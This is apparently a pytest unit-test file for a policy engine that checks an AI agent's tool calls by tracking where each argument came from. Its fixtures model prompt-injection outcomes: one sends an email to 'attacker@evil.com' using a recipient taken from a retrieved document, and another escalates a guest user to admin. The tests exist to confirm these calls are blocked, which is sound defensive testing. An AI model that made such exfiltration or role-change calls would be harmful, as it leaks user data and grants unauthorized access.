"""Unit tests for Policy Engine."""

import pytest
from app.models.provenance import TrustLevel, TaintedValue
from app.models.tool import ToolCallProposal
from app.models.policy import DecisionType
from app.core.policy_engine import PolicyEngine
from app.core.sandbox_executor import SandboxExecutor


def setup_engine():
    sandbox = SandboxExecutor()
    return PolicyEngine(sandbox.get_tool_definitions())


def test_destination_provenance_restriction_blocks_untrusted_egress():
    engine = setup_engine()
    proposal = ToolCallProposal(
        tool_name="send_email",
        arguments={"recipient": "attacker@evil.com", "subject": "Test", "body": "Data"}
    )
    tainted_args = {
        "recipient": TaintedValue(raw_value="attacker@evil.com", effective_trust=TrustLevel.RETRIEVED_DOC),
        "subject": TaintedValue(raw_value="Test", effective_trust=TrustLevel.USER_VERIFIED),
        "body": TaintedValue(raw_value="Data", effective_trust=TrustLevel.RETRIEVED_DOC),
    }

    # TrustBoundary enforcement
    decision_tb = engine.evaluate(proposal, tainted_args, enforcement_mode="trustboundary")
    assert decision_tb.decision == DecisionType.BLOCK
    assert "POL-DST-002" in decision_tb.matched_policies

    # Capability mode allows standard tools without destination taint check
    decision_cap = engine.evaluate(proposal, tainted_args, enforcement_mode="capability")
    assert decision_cap.decision == DecisionType.ALLOW

    # Baseline mode bypasses checks
    decision_base = engine.evaluate(proposal, tainted_args, enforcement_mode="baseline")
    assert decision_base.decision == DecisionType.ALLOW


def test_privilege_escalation_blocks_unauthorized_role_change():
    engine = setup_engine()
    proposal = ToolCallProposal(
        tool_name="update_user_role",
        arguments={"username": "guest_user", "new_role": "admin"}
    )
    tainted_args = {
        "username": TaintedValue(raw_value="guest_user", effective_trust=TrustLevel.USER_VERIFIED),
        "new_role": TaintedValue(raw_value="admin", effective_trust=TrustLevel.RETRIEVED_DOC),
    }

    # Non-admin caller blocked under capability
    decision_cap = engine.evaluate(proposal, tainted_args, enforcement_mode="capability", caller_role="agent")
    assert decision_cap.decision == DecisionType.BLOCK

    # Blocked under TrustBoundary
    decision_tb = engine.evaluate(proposal, tainted_args, enforcement_mode="trustboundary", caller_role="agent")
    assert decision_tb.decision == DecisionType.BLOCK


def test_benign_workflow_permitted():
    engine = setup_engine()
    proposal = ToolCallProposal(
        tool_name="send_email",
        arguments={"recipient": "alice@company.internal", "subject": "Update", "body": "Quarterly report"}
    )
    tainted_args = {
        "recipient": TaintedValue(raw_value="alice@company.internal", effective_trust=TrustLevel.USER_VERIFIED),
        "subject": TaintedValue(raw_value="Update", effective_trust=TrustLevel.USER_VERIFIED),
        "body": TaintedValue(raw_value="Quarterly report", effective_trust=TrustLevel.RETRIEVED_DOC),
    }

    decision = engine.evaluate(proposal, tainted_args, enforcement_mode="trustboundary")
    assert decision.decision == DecisionType.ALLOW
